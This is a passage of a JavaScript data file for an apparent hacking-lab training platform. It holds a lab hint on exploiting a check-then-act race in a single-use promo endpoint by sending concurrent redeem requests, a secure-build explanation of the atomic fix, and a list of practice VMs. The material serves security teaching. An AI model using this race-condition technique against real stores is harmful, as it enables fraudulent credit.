      'On high price and discount are server-authoritative (only capped server coupons like SAVE20 apply, not enough). The single-use WELCOME promo (+250) redeems with a check-then-act gap: fire many /api/redeem at once (the ⚡ Redeem ×20 button, or Burp Intruder single-packet) so they all pass the "already redeemed?" check before any commits — the wallet is credited several times. Push it past 500, then buy the vault at the honest price. Sequentially you only get one +250 (350 < 500).',
    ],
    impossible:
      'The secure build makes price and discount server-authoritative (client unitPrice/discountPercent are ignored; only a validated, capped server coupon applies) AND makes the promo redemption atomic — the redemption is claimed synchronously BEFORE the await, so a burst of concurrent requests yields exactly one winner and the rest get 409. One +250 leaves you at 350, short of the 500 vault, and no client-supplied price/discount is honored. Lesson: decide value on the server, range-check every field, and make use-once/buy-once/limited-stock operations atomic (unique constraint, INSERT ... ON CONFLICT, SELECT ... FOR UPDATE, compare-and-set, or a per-key lock) so the claim has no time-of-check-to-time-of-use gap.',
  },
];

// Machine Labs — deployable virtual machines (front-end only for now; the
// deploy/backend orchestration lands later). `role` drives the chip colour:
// attacker (green) vs target (red).
export const MACHINES = [
  {
    id: 'kali', name: 'Kali Linux', icon: 'terminal', os: 'LINUX', role: 'attacker',
    desc: 'Full offensive toolkit — Metasploit, Burp Suite, nmap, and 600+ tools preloaded.',
    specs: '2 vCPU · 4 GB RAM',
  },
  {
    id: 'vulnhub', name: 'VulnHub Machines', icon: 'target', os: 'LINUX', role: 'target',
    desc: 'Community boot-to-root vulnerable VMs to practice full exploitation chains.',
    specs: '1 vCPU · 2 GB RAM',
  },
  {
    id: 'winserver', name: 'Windows Server', icon: 'server', os: 'WINDOWS', role: 'target',
    desc: 'Active Directory lab — enumerate, escalate privileges, and pivot across a domain.',
    specs: '4 vCPU · 8 GB RAM',
  },
  {
    id: 'winmachine', name: 'Windows Machine', icon: 'windows', os: 'WINDOWS', role: 'target',
    desc: 'Standalone Windows workstation for privilege escalation and post-exploitation.',
    specs: '2 vCPU · 4 GB RAM',
  },
];

export function getLabsByModule(moduleId) {
  return LABS.filter(lab => lab.module === moduleId);
}

export function getLabById(id) {
  return LABS.find(lab => lab.id === id);
}

export function getDifficultyColor(difficulty) {
  const colors = {
    easy: '#44ff44',
    medium: '#ffaa00',
    hard: '#ff4444',
  };
  return colors[difficulty] || '#888';
}

export function getTotalPoints() {
  return LABS.reduce((sum, lab) => sum + lab.points, 0);
}
